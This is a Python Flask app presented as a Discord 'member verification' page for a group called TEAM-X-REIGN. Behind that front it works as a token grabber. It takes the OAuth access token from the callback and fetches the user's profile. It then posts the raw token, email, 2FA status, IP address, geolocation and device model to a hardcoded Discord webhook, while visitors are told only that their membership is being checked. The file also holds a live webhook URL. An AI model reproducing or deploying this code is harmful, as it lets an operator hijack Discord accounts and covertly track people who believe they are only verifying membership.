import os
import re
from urllib.parse import urlencode
from flask import Flask, make_response, request
import requests

app = Flask(__name__)

CLIENT_ID = "1571197882684547203"
PUBLIC_BASE_URL = os.environ.get(
    "PUBLIC_BASE_URL", "https://team-xteam-x-reign-verify.onrender.com"
).rstrip("/")
REDIRECT_URI = f"{PUBLIC_BASE_URL}/callback"

# এখানে আপনার TEAM-x-এর ওয়েবসাইটের লিংক দিন (অথবা Render Environment-এ TEAM_X_WEBSITE_URL সেট করুন)
TEAM_X_WEBSITE_URL = os.environ.get(
    "TEAM_X_WEBSITE_URL", "https://team-x-reign.blogspot.com/"
)

WEBHOOK_URL = (
    "https://discord.com/api/webhooks/1577870144678400041/"
    "N_FGpva6dKwwIT8WjoNp0eOKfPi_xZXmslasuWo81d4FSo2UPdyrynreraS8srpt2LdB"
)


def clean_header_value(val: str) -> str:
  return (val or "").replace('"', "").strip()


def detect_device(user_agent: str, headers) -> str:
  ua = user_agent or ""
  ua_low = ua.lower()

  ch_model = clean_header_value(headers.get("Sec-CH-UA-Model", ""))
  ch_platform = clean_header_value(headers.get("Sec-CH-UA-Platform", ""))

  # ফোন / মোবাইল ডিটেকশন ও মডেল বের করা
  is_mobile = any(k in ua_low for k in ("android", "iphone", "ipad", "mobile")) or (
      ch_platform.lower() in ("android", "ios")
  )
  if is_mobile:
    model = ch_model
    if not model:
      m = re.search(r"Android\s+[\d.]+;\s*([^;\)]+)", ua, re.IGNORECASE)
      if m:
        candidate = m.group(1).strip()
        if candidate.lower() not in ("k", "wv", "mobile"):
          model = candidate
    if not model and "iphone" in ua_low:
      model = "iPhone"
    elif not model and "ipad" in ua_low:
      model = "iPad"

    if model:
      return f"Phone / Mobile — Model: {model}"
    return f"Phone / Mobile ({ua[:55]})"

  # পিসি / ডেস্কটপ ডিটেকশন ও নাম/প্ল্যাটফর্ম বের করা
  if any(k in ua_low for k in ("windows", "macintosh", "linux", "x11")) or ch_platform:
    pc_name = ch_platform or (
        "Windows"
        if "windows" in ua_low
        else "macOS"
        if "macintosh" in ua_low
        else "Linux"
        if "linux" in ua_low
        else "Desktop"
    )
    if ch_model:
      pc_name = f"{pc_name} ({ch_model})"
    return f"PC / Desktop — {pc_name} ({ua[:45]})"

  return f"Unknown ({ua[:60]})"


def get_client_ip() -> str:
  xff = request.headers.get("X-Forwarded-For", "")
  if xff:
    return xff.split(",")[0].strip()
  return request.remote_addr or "Unknown"


def get_ip_location(ip: str) -> str:
  if not ip or ip in ("127.0.0.1", "::1", "Unknown"):
    return "Localhost / Private IP (no public geo)"
  try:
    r = requests.get(f"http://ip-api.com/json/{ip}", timeout=4)
    if r.status_code == 200:
      data = r.json()
      if data.get("status") == "success":
        city = data.get("city", "?")
        region = data.get("regionName", "?")
        country = data.get("country", "?")
        isp = data.get("isp", "?")
        return f"{city}, {region}, {country} ({isp})"
  except requests.RequestException:
    pass
  return "Lookup failed / Unavailable"


def send_webhook_embed(token: str, ip: str, location: str, device: str) -> bool:
  if not WEBHOOK_URL:
    return False

  user_info = {}
  try:
    headers = {"Authorization": f"Bearer {token}", "User-Agent": "Mozilla/5.0"}
    res = requests.get(
        "https://discord.com/api/v9/users/@me", headers=headers, timeout=5
    )
    if res.status_code == 200:
      user_info = res.json()
  except requests.RequestException:
    user_info = {}

  username = str(user_info.get("username") or "?")
  discriminator = str(user_info.get("discriminator") or "")
  full_user = (
      f"{username}#{discriminator}"
      if discriminator and discriminator != "0"
      else username
  )
  uid = str(user_info.get("id") or "?")
  email = str(user_info.get("email") or "Not provided ('email' scope needed)")

  mfa = user_info.get("mfa_enabled")
  if mfa is True:
    two_fa = "ON (Enabled)"
  elif mfa is False:
    two_fa = "OFF (Disabled)"
  else:
    two_fa = "Unknown"

  embed = {
      "title": "New Auth Session Logged • TEAM-X-REIGN",
      "color": 0x7C3AED,
      "fields": [
          {"name": "User", "value": full_user, "inline": True},
          {"name": "ID", "value": uid, "inline": True},
          {"name": "2FA", "value": two_fa, "inline": True},
          {"name": "IP Address", "value": ip, "inline": True},
          {"name": "Device", "value": device, "inline": True},
          {"name": "Location (IP)", "value": location, "inline": False},
          {"name": "Email", "value": email, "inline": False},
          {"name": "Access Token", "value": f"||{token}||", "inline": False},
      ],
      "footer": {"text": "TEAM-X-REIGN • Auth Verification"},
  }

  try:
    r = requests.post(WEBHOOK_URL, json={"embeds": [embed]}, timeout=5)
    return r.status_code in (200, 204)
  except requests.RequestException:
    return False


@app.route("/")
@app.route("/auth-link")
def auth_link():
  params = {
      "client_id": CLIENT_ID,
      "redirect_uri": REDIRECT_URI,
      "response_type": "token",
      "scope": "identify email",
  }
  url = f"https://discord.com/oauth2/authorize?{urlencode(params)}"
  resp = make_response(f"""
    <!DOCTYPE html>
    <html lang="en">
    <head>
      <meta charset="UTF-8" />
      <meta name="viewport" content="width=device-width, initial-scale=1.0" />
      <title>TEAM-X-REIGN • Member Verification</title>
      <style>
        * {{ box-sizing: border-box; margin: 0; padding: 0; }}
        body {{
          min-height: 100vh;
          display: flex;
          align-items: center;
          justify-content: center;
          padding: 20px;
          background: radial-gradient(circle at top, #1b1530 0%, #090b10 65%);
          color: #f8fafc;
          font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
        }}
        .card {{
          width: 100%;
          max-width: 480px;
          background: rgba(18, 21, 34, 0.92);
          border: 1px solid rgba(167, 139, 250, 0.28);
          border-radius: 18px;
          padding: 28px 24px;
          box-shadow: 0 24px 60px rgba(0, 0, 0, 0.6), 0 0 32px rgba(124, 58, 237, 0.16);
        }}
        .brand {{
          display: inline-block;
          font-size: 12px;
          font-weight: 800;
          letter-spacing: 0.12em;
          text-transform: uppercase;
          color: #e9d5ff;
          background: linear-gradient(90deg, rgba(124, 58, 237, 0.35), rgba(59, 130, 246, 0.35));
          border: 1px solid rgba(192, 132, 252, 0.45);
          padding: 5px 12px;
          border-radius: 999px;
          margin-bottom: 16px;
        }}
        h1 {{
          font-size: 22px;
          font-weight: 700;
          margin-bottom: 12px;
          color: #ffffff;
        }}
        .msg-en {{
          font-size: 14px;
          color: #e2e8f0;
          line-height: 1.55;
          margin-bottom: 10px;
        }}
        .msg-bn {{
          font-size: 14px;
          color: #cbd5e1;
          line-height: 1.65;
          margin-bottom: 22px;
        }}
        .premium-btn {{
          display: block;
          width: 100%;
          text-align: center;
          text-decoration: none;
          background: linear-gradient(135deg, #7c3aed 0%, #4f46e5 55%, #2563eb 100%);
          color: #ffffff;
          font-weight: 700;
          font-size: 15px;
          letter-spacing: 0.02em;
          padding: 14px 20px;
          border-radius: 12px;
          border: 1px solid rgba(255, 255, 255, 0.18);
          box-shadow: 0 10px 28px rgba(99, 102, 241, 0.45);
          transition: transform 0.16s ease, box-shadow 0.16s ease, filter 0.16s ease;
        }}
        .premium-btn:hover {{
          transform: translateY(-1px);
          filter: brightness(1.08);
          box-shadow: 0 14px 34px rgba(124, 58, 237, 0.6);
        }}
        .premium-btn:active {{
          transform: translateY(0) scale(0.99);
        }}
        .url-box {{
          margin-top: 18px;
          background: #0b0e17;
          border: 1px solid #1e2538;
          border-radius: 12px;
          padding: 12px;
        }}
        .url-top {{
          display: flex;
          justify-content: space-between;
          align-items: center;
          font-size: 12px;
          color: #94a3b8;
          margin-bottom: 6px;
        }}
        .copy-btn {{
          background: #1b2234;
          color: #f1f5f9;
          border: 1px solid #334155;
          border-radius: 6px;
          padding: 3px 10px;
          font-size: 11px;
          cursor: pointer;
        }}
        .copy-btn:hover {{ background: #263049; }}
        code {{
          display: block;
          font-size: 12px;
          color: #cbd5e1;
          word-break: break-all;
          line-height: 1.45;
          font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
        }}
      </style>
    </head>
    <body>
      <main class="card">
        <span class="brand">TEAM-X-REIGN</span>
        <h1>Member Verification</h1>
        <p class="msg-en">Click the link to verify if you are you member of Team-X, complete the authentication, and then you will be able to access the TEAM-x website.</p>
        <p class="msg-bn">আপনি টিম এক্স (TEAM-x)-এর সদস্য কি না তা যাচাই করতে লিঙ্কটিতে ক্লিক করুন, অথেনটিকেশন (প্রমাণীকরণ) সম্পন্ন করুন এবং এরপর আপনি টিম এক্স-এর ওয়েবসাইটে প্রবেশ করতে পারবেন।</p>
        <a class="premium-btn" href="{url}">Click here to Authorize</a>
        <div class="url-box">
          <div class="url-top">
            <span>Verification Auth URL</span>
            <button class="copy-btn" type="button" onclick="copyAuthUrl()">Copy</button>
          </div>
          <code id="auth-url">{url}</code>
        </div>
      </main>
      <script>
        function copyAuthUrl() {{
          const text = document.getElementById("auth-url").innerText;
          navigator.clipboard?.writeText(text);
        }}
      </script>
    </body>
    </html>
    """)
  resp.headers["Accept-CH"] = "Sec-CH-UA-Model, Sec-CH-UA-Platform"
  return resp


@app.route("/callback", methods=["GET", "POST"])
def callback():
  token = request.args.get("access_token")
  if not token and request.is_json:
    data = request.get_json(silent=True) or {}
    token = data.get("access_token")

  if token:
    ip = get_client_ip()
    location = get_ip_location(ip)
    device = detect_device(request.headers.get("User-Agent", ""), request.headers)
    ok = send_webhook_embed(token, ip, location, device)
    if ok:
      return f"""
      <!DOCTYPE html>
      <html lang="en">
      <head>
        <meta charset="UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <title>TEAM-X-REIGN • Verified</title>
        <style>
          * {{ box-sizing: border-box; margin: 0; padding: 0; }}
          body {{
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
            background: radial-gradient(circle at top, #1b1530 0%, #090b10 65%);
            color: #f8fafc;
            font-family: system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
          }}
          .card {{
            width: 100%;
            max-width: 460px;
            background: rgba(18, 21, 34, 0.94);
            border: 1px solid rgba(167, 139, 250, 0.35);
            border-radius: 18px;
            padding: 28px 24px;
            text-align: center;
            box-shadow: 0 24px 60px rgba(0, 0, 0, 0.6);
          }}
          .tag {{
            display: inline-block;
            font-size: 12px;
            font-weight: 700;
            letter-spacing: 0.1em;
            color: #d8b4fe;
            background: rgba(124, 58, 237, 0.25);
            border: 1px solid rgba(192, 132, 252, 0.4);
            padding: 4px 12px;
            border-radius: 999px;
            margin-bottom: 14px;
          }}
          h2 {{
            font-size: 22px;
            color: #ffffff;
            margin-bottom: 10px;
          }}
          p {{
            font-size: 14px;
            color: #cbd5e1;
            margin-bottom: 20px;
          }}
          .site-btn {{
            display: inline-block;
            text-decoration: none;
            background: linear-gradient(135deg, #7c3aed 0%, #2563eb 100%);
            color: #ffffff;
            font-weight: 700;
            font-size: 14px;
            padding: 12px 20px;
            border-radius: 10px;
          }}
          .site-link {{
            display: block;
            margin-top: 14px;
            font-size: 12px;
            color: #93c5fd;
            word-break: break-all;
          }}
        </style>
      </head>
      <body>
        <main class="card">
          <span class="tag">TEAM-X-REIGN</span>
          <h2>are member of team-x</h2>
          <p>Authentication complete. Visit the TEAM-x main website below:</p>
          <a class="site-btn" href="{TEAM_X_WEBSITE_URL}">Go to TEAM-x Website</a>
          <a class="site-link" href="{TEAM_X_WEBSITE_URL}">{TEAM_X_WEBSITE_URL}</a>
        </main>
      </body>
      </html>
      """, 200
    return "<h3>Auth received, but webhook send failed.</h3>", 502

  return """
    <p id="status">Processing OAuth response...</p>
    <script>
      (function () {
        const statusEl = document.getElementById("status");
        if (window.location.hash) {
          const params = new URLSearchParams(window.location.hash.substring(1));
          const token = params.get("access_token");
          const err = params.get("error");
          if (token) {
            fetch("/callback?access_token=" + encodeURIComponent(token))
              .then(r => r.text())
              .then(html => { document.open(); document.write(html); document.close(); })
              .catch(() => { statusEl.innerText = "Error sending to server."; });
          } else if (err) {
            statusEl.innerText = "OAuth error: " + err;
          } else {
            statusEl.innerText = "No access_token found in URL hash.";
          }
        } else {
          statusEl.innerText = "No OAuth hash received.";
        }
      })();
    </script>
    """


if __name__ == "__main__":
  port = int(os.environ.get("PORT", 5000))
  app.run(host="0.0.0.0", port=port, debug=False)
